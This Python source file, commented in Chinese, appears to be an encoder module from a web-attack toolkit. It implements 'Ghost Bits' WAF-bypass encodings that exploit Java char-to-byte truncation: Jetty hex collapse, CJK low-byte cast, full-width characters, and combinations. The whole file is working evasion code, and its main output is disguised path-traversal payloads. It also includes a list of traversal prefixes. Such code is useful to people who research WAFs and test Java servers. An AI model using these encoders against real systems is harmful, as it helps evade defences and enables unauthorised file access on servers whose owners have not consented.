"""Ghost Bits 编码器

基于 Black Hat Asia 26 "Cast Attack: A New Threat Posed by Ghost Bits in Java"
实现 4 种编码技术，利用 Java 生态中 char(16bit)→byte(8bit) 的隐式截断绕过 WAF。

技术:
  jetty_hex     — Jetty TypeUtil.convertHexDigit 位运算坍缩 (CVE-2023-32315)
  unicode_cast  — Unicode 字符 (ch & 0xFF) 截断为 ASCII (CVE-2025-7962)
  fullwidth     — 全角字符 URL 编码 (CVE-2025-41242)
  combo         — 组合以上技术，对路径穿越 payload 生成全部变体
"""

from typing import List, Dict, Tuple
from urllib.parse import quote

from modules.encoders.base import BaseEncoder, EncodedPayload


# ============================================================
# 技术 A: Jetty Hex Collapse
# ============================================================
# Jetty TypeUtil.convertHexDigit(int c) 算法:
#   d = ((c & 0x1F) + ((c >> 6) * 25)) - 16
# 对于 c < 64 (c >> 6 == 0): d = (c & 0x1F) - 16
# 非 hex 字符 0x3A-0x3F (':;<=>?') 的 (c & 0x1F) 恰好落在 26-31，对应 hex 数字 A-F
JETTY_HEX_COLLAPSE: Dict[str, str] = {
    ":": "A",  # 0x3A & 0x1F = 26, 26+0-16 = 10 = A
    ";": "B",  # 0x3B & 0x1F = 27, 27+0-16 = 11 = B
    "<": "C",  # 0x3C & 0x1F = 28, 28+0-16 = 12 = C
    "=": "D",  # 0x3D & 0x1F = 29, 29+0-16 = 13 = D
    ">": "E",  # 0x3E & 0x1F = 30, 30+0-16 = 14 = E
    "?": "F",  # 0x3F & 0x1F = 31, 31+0-16 = 15 = F
    "@": "9",  # 0x40 & 0x1F = 0, 0+25-16 = 9
    "`": "9",  # 0x60 & 0x1F = 0, 0+25-16 = 9
}

# 对每个 hex digit，列出能坍缩成它的非标准字符 (不含 0-9A-Fa-f)
HEX_COLLAPSE_TO_DIGIT: Dict[str, List[str]] = {}
for _ch, _hex in JETTY_HEX_COLLAPSE.items():
    HEX_COLLAPSE_TO_DIGIT.setdefault(_hex, []).append(_ch)
# Hex digit E 还可由 0x1E (不可打印) 坍缩得到，但我们只用可打印的
# Hex digit F 还可由 0x1F (不可打印) 坍缩得到

# ASCII 字节 -> Jetty hex collapse 变体列表
# 例如 '.' (0x2E) -> '%2>' (因为 '>' 坍缩为 E)
def _build_jetty_table() -> Dict[int, List[str]]:
    """构建 ASCII byte -> Jetty %XX 变体映射表"""
    table: Dict[int, List[str]] = {}
    for byte_val in range(256):
        variants = []
        high = (byte_val >> 4) & 0xF
        low = byte_val & 0xF

        high_hex = hex(high)[2:].upper()  # '2' for 0x2E
        low_candidates = [hex(low)[2:].upper()]  # standard hex digit
        if hex(low)[2:].upper() in HEX_COLLAPSE_TO_DIGIT:
            low_candidates.extend(HEX_COLLAPSE_TO_DIGIT[hex(low)[2:].upper()])

        high_candidates = [hex(high)[2:].upper()]
        if hex(high)[2:].upper() in HEX_COLLAPSE_TO_DIGIT:
            high_candidates.extend(HEX_COLLAPSE_TO_DIGIT[hex(high)[2:].upper()])

        for hc in high_candidates:
            for lc in low_candidates:
                encoded = f"%{hc}{lc}"
                if encoded != f"%{high_hex}{hex(low)[2:].upper()}":  # 排除标准编码
                    variants.append(encoded)

        if variants:
            table[byte_val] = variants
    return table


JETTY_BYTE_TABLE: Dict[int, List[str]] = _build_jetty_table()

# 关键字节的 Jetty 变体 (硬编码文档化)
# '.' (0x2E): standard '%2E', collapse '%2>' '%2?' → all decode to '.'
# '/' (0x2F): standard '%2F', collapse '%2?' → decodes to '/'

# ============================================================
# 技术 B: Unicode Byte Cast
# ============================================================
# 选择 Unicode 字符使其 ch & 0xFF == target_byte
# 优先 CJK 字符 (看起来像正常中文URL参数)


def _find_cjk_for_byte(byte_val: int, count: int = 3) -> List[int]:
    """在 CJK 和其他高位 Unicode 中查找 low byte == byte_val 的码点"""
    result = []
    # CJK Unified Ideographs: U+4E00 - U+9FFF
    bases = [0x4E00, 0x4F00, 0x5000, 0x5100, 0x5200,
             0x5300, 0x5400, 0x5500, 0x5600, 0x5700,
             0x5800, 0x5900, 0x5A00, 0x5B00, 0x5C00,
             0x5D00, 0x5E00, 0x5F00, 0x6000, 0x6100,
             0x6200, 0x6300, 0x6400, 0x6500, 0x6600,
             0x6700, 0x6800, 0x6900, 0x6A00, 0x6B00,
             0x6C00, 0x6D00, 0x6E00, 0x6F00,
             0x7000, 0x7100, 0x7200, 0x7300, 0x7400,
             0x7500, 0x7600, 0x7700, 0x7800, 0x7900,
             0x7A00, 0x7B00, 0x7C00, 0x7D00, 0x7E00,
             0x7F00, 0x8000, 0x8100, 0x8200, 0x8300,
             0x8400, 0x8500, 0x8600, 0x8700, 0x8800,
             0x8900, 0x8A00, 0x8B00, 0x8C00, 0x8D00,
             0x8E00, 0x8F00, 0x9000, 0x9100, 0x9200,
             0x9300, 0x9400, 0x9500, 0x9600, 0x9700,
             0x9800, 0x9900, 0x9A00, 0x9B00, 0x9C00,
             0x9D00, 0x9E00, 0x9F00,
             ]
    for base in bases:
        cp = base + byte_val
        if 0x4E00 <= cp <= 0x9FFF:
            result.append(cp)
            if len(result) >= count:
                return result
    return result


def _build_unicode_byte_table(count: int = 2) -> Dict[int, List[str]]:
    """构建 ASCII byte → Unicode 字符列表 (ch & 0xFF == byte_val)"""
    table: Dict[int, List[str]] = {}
    for byte_val in range(256):
        codepoints = _find_cjk_for_byte(byte_val, count)
        if codepoints:
            table[byte_val] = [chr(cp) for cp in codepoints]
    return table


UNICODE_BYTE_TABLE: Dict[int, List[str]] = _build_unicode_byte_table(count=2)

# 关键字节文档化:
# '.' (0x2E): U+4E2E(丮), U+4F2E(伮), U+502E(倮), U+962E(阮)
# '/' (0x2F): U+4E2F(丯), U+4F2F(伯), U+502F(倯), U+962F(阯)
# 'c' (0x63): U+4E63(乣), U+4F63(佣)
# 'l' (0x6C): U+4E6C(乬), U+4F6C(佬)
# 'a' (0x61): U+4E61(乡), U+4F61(佡)
# 's' (0x73): U+4E73(乳), U+4F73(佳)
# '\r'(0x0D): U+4E0D(不), U+4F0D(伍)
# '\n'(0x0A): U+4E0A(上), U+4F0A(伺)

# ============================================================
# 技术 C: Full-Width URL Encoding
# ============================================================
FULLWIDTH_MAP: Dict[str, str] = {
    ".": "．",  # FULLWIDTH FULL STOP
    "/": "／",  # FULLWIDTH SOLIDUS
    "0": "０", "1": "１", "2": "２", "3": "３", "4": "４",
    "5": "５", "6": "６", "7": "７", "8": "８", "9": "９",
    "A": "Ａ", "B": "Ｂ", "C": "Ｃ", "D": "Ｄ", "E": "Ｅ",
    "F": "Ｆ", "G": "Ｇ", "H": "Ｈ", "I": "Ｉ", "J": "Ｊ",
    "K": "Ｋ", "L": "Ｌ", "M": "Ｍ", "N": "Ｎ", "O": "Ｏ",
    "P": "Ｐ", "Q": "Ｑ", "R": "Ｒ", "S": "Ｓ", "T": "Ｔ",
    "U": "Ｕ", "V": "Ｖ", "W": "Ｗ", "X": "Ｘ", "Y": "Ｙ",
    "Z": "Ｚ",
    "a": "ａ", "b": "ｂ", "c": "ｃ", "d": "ｄ", "e": "ｅ",
    "f": "ｆ", "g": "ｇ", "h": "ｈ", "i": "ｉ", "j": "ｊ",
    "k": "ｋ", "l": "ｌ", "m": "ｍ", "n": "ｎ", "o": "ｏ",
    "p": "ｐ", "q": "ｑ", "r": "ｒ", "s": "ｓ", "t": "ｔ",
    "u": "ｕ", "v": "ｖ", "w": "ｗ", "x": "ｘ", "y": "ｙ",
    "z": "ｚ",
    "-": "－",  # FULLWIDTH HYPHEN-MINUS
}


class GhostBitsEncoder(BaseEncoder):
    name = "ghost_bits"
    description = "Ghost Bits 编码器 - Jetty Hex Collapse / Unicode Cast / Full-Width / Combo"
    techniques = ["jetty_hex", "unicode_cast", "fullwidth", "combo"]

    def encode(self, payload: str) -> List[EncodedPayload]:
        results: List[EncodedPayload] = []

        # 技术 A: Jetty Hex Collapse
        results.extend(self._encode_jetty_hex(payload))

        # 技术 B: Unicode Byte Cast
        results.extend(self._encode_unicode_cast(payload))

        # 技术 C: Full-Width
        results.extend(self._encode_fullwidth(payload))

        # 技术 D: Combo (对路径穿越特别有效)
        results.extend(self._encode_combo(payload))

        # 去重
        seen = set()
        unique = []
        for r in results:
            if r.encoded not in seen:
                seen.add(r.encoded)
                unique.append(r)
        return unique

    # ---- 技术 A ----

    def _encode_jetty_hex(self, payload: str) -> List[EncodedPayload]:
        """用 Jetty hex collapse 编码整个 payload"""
        results = []
        encoded_chars = []
        has_any = False
        for ch in payload:
            byte_val = ord(ch)
            if byte_val < 256 and byte_val in JETTY_BYTE_TABLE:
                variants = JETTY_BYTE_TABLE[byte_val]
                encoded_chars.append(variants[0])  # 取第一个变体
                has_any = True
            else:
                encoded_chars.append(quote(ch, safe=''))
        if has_any:
            encoded = "".join(encoded_chars)
            results.append(EncodedPayload(
                raw=payload, encoded=encoded,
                technique="jetty_hex",
                description=f"Jetty hex collapse: {payload!r} → {encoded!r}"
            ))

        # 只编码路径穿越关键字符: . 和 /
        results.extend(self._encode_jetty_dots(payload))
        return results

    def _encode_jetty_dots(self, payload: str) -> List[EncodedPayload]:
        """Jetty hex collapse 编码 '.' 和 '/' """
        dot_variants = JETTY_BYTE_TABLE.get(0x2E, [])
        slash_variants = JETTY_BYTE_TABLE.get(0x2F, [])

        if not dot_variants:
            return []

        results = []
        for dot_enc in dot_variants:
            for slash_enc in slash_variants:
                encoded = payload.replace(".", dot_enc).replace("/", slash_enc)
                if encoded != payload:
                    results.append(EncodedPayload(
                        raw=payload, encoded=encoded,
                        technique="jetty_hex",
                        description=f"Jetty hex collapse dots: {payload!r} → {encoded!r}"
                    ))
        return results

    # ---- 技术 B ----

    def _encode_unicode_cast(self, payload: str) -> List[EncodedPayload]:
        """用 Unicode Byte Cast 编码 ASCII 字符"""
        results = []
        for idx, variant in enumerate(self._unicode_variants(payload, count=2)):
            encoded = "".join(variant)
            if encoded != payload:
                results.append(EncodedPayload(
                    raw=payload, encoded=encoded,
                    technique="unicode_cast",
                    description=f"Unicode byte cast v{idx+1}: {payload!r} → {encoded!r}"
                ))
        return results

    def _unicode_variants(self, payload: str, count: int = 2):
        """生成 count 组 Unicode 替换方案"""
        if count < 1:
            return

        # 为每个字符准备候选列表
        char_candidates = []
        for ch in payload:
            byte_val = ord(ch)
            if byte_val < 256 and byte_val in UNICODE_BYTE_TABLE:
                candidates = UNICODE_BYTE_TABLE[byte_val]
                if candidates:
                    char_candidates.append(candidates[:count])
                else:
                    char_candidates.append([ch])
            else:
                char_candidates.append([ch])

        for variant_idx in range(count):
            variant = []
            for candidates in char_candidates:
                variant.append(candidates[min(variant_idx, len(candidates) - 1)])
            yield variant

    # ---- 技术 C ----

    def _encode_fullwidth(self, payload: str) -> List[EncodedPayload]:
        """用全角字符 URL 编码"""
        encoded_chars = []
        has_any = False
        for ch in payload:
            if ch in FULLWIDTH_MAP:
                encoded_chars.append(FULLWIDTH_MAP[ch])
                has_any = True
            else:
                encoded_chars.append(ch)

        if has_any:
            fullwidth_str = "".join(encoded_chars)
            # URL 编码全角字符 (UTF-8)
            url_encoded = quote(fullwidth_str, safe='')
            results = [EncodedPayload(
                raw=payload, encoded=url_encoded,
                technique="fullwidth",
                description=f"Full-width URL encoding: {payload!r} → {url_encoded!r}"
            )]
            # 也返回未 URL 编码的全角版本 (用于 POST body / header)
            results.append(EncodedPayload(
                raw=payload, encoded=fullwidth_str,
                technique="fullwidth",
                description=f"Full-width raw: {payload!r} → {fullwidth_str!r}"
            ))
            return results
        return []

    # ---- 技术 D: Combo ----

    def _encode_combo(self, payload: str) -> List[EncodedPayload]:
        """组合编码：路径穿越专用 — 对 '../' 各段独立编码后组合"""
        # 只对包含 ../ 的路径穿越 payload 做组合
        if "../" not in payload and "..\\" not in payload:
            return []

        results = []
        # 将 payload 按路径分隔符拆成段
        segments = payload.replace("\\", "/").split("/")

        # 每段的编码选项
        segment_variants: List[List[str]] = []
        for seg in segments:
            opts = [seg]  # 原始段
            if seg == "..":
                # .. 的四种编码
                opts.extend(self._encode_dotdot_jetty())
                opts.extend(self._encode_dotdot_fullwidth())
                opts.extend(self._encode_dotdot_unicode())
            elif seg:
                # 非 .. 段，用 jetty hex 编码
                jetty_encoded = "".join([
                    JETTY_BYTE_TABLE.get(ord(ch), [ch])[0]
                    if ord(ch) < 256 and ord(ch) in JETTY_BYTE_TABLE
                    else ch
                    for ch in seg
                ])
                if jetty_encoded != seg:
                    opts.append(jetty_encoded)
            segment_variants.append(opts)

        # 笛卡尔积生成变体 (限制最多 50 个)
        from itertools import product as cartesian_product
        count = 0
        for combo in cartesian_product(*segment_variants):
            if count >= 50:
                break
            encoded = "/".join(combo)
            if encoded != payload:
                results.append(EncodedPayload(
                    raw=payload, encoded=encoded,
                    technique="combo",
                    description=f"Combo encoding: {payload!r} → {encoded!r}"
                ))
                count += 1

        return results

    def _encode_dotdot_jetty(self) -> List[str]:
        """.. 的 Jetty hex collapse 变体"""
        variants = []
        dot_opts = JETTY_BYTE_TABLE.get(0x2E, [])
        for d1 in dot_opts:
            for d2 in dot_opts:
                variants.append(f"{d1}{d2}")
        return variants

    def _encode_dotdot_fullwidth(self) -> List[str]:
        """.. 的全角编码变体"""
        fw = FULLWIDTH_MAP.get(".", ".")
        return [f"{fw}{fw}"]

    def _encode_dotdot_unicode(self) -> List[str]:
        """.. 的 Unicode Byte Cast 变体"""
        dot_chars = UNICODE_BYTE_TABLE.get(0x2E, [])
        variants = []
        for d1 in dot_chars:
            for d2 in dot_chars:
                variants.append(f"{d1}{d2}")
        return variants


# ============================================================
# 路径穿越专用快捷函数
# ============================================================

_PATH_TRAVERSAL_PREFIXES = [
    "../", "..\\", "....//", "....\\\\",
    "..;/", "..%2f", "..%252f",
    "%2e%2e/", "%2e%2e%2f", "%252e%252e%252f",
]

_encoder_instance = None


def _get_encoder() -> GhostBitsEncoder:
    global _encoder_instance
    if _encoder_instance is None:
        _encoder_instance = GhostBitsEncoder()
    return _encoder_instance


def encode_path_traversal(path: str, max_variants: int = 80) -> List[str]:
    """对路径穿越 payload 生成 Ghost Bits 编码变体列表

    自动检测是否需要编码（仅处理包含 ../ 的 payload），
    返回去重后的编码字符串列表。
    """
    has_traversal = any(p in path for p in _PATH_TRAVERSAL_PREFIXES)
    if not has_traversal:
        return []

    encoder = _get_encoder()
    variants = encoder.get_variants(path)
    return variants[:max_variants]


def encode_ascii(payload: str, techniques: List[str] = None) -> List[str]:
    """对任意 ASCII payload 生成 Ghost Bits 编码变体"""
    encoder = _get_encoder()
    results = encoder.encode(payload)
    if techniques:
        results = [r for r in results if r.technique in techniques]
    return [r.encoded for r in results]
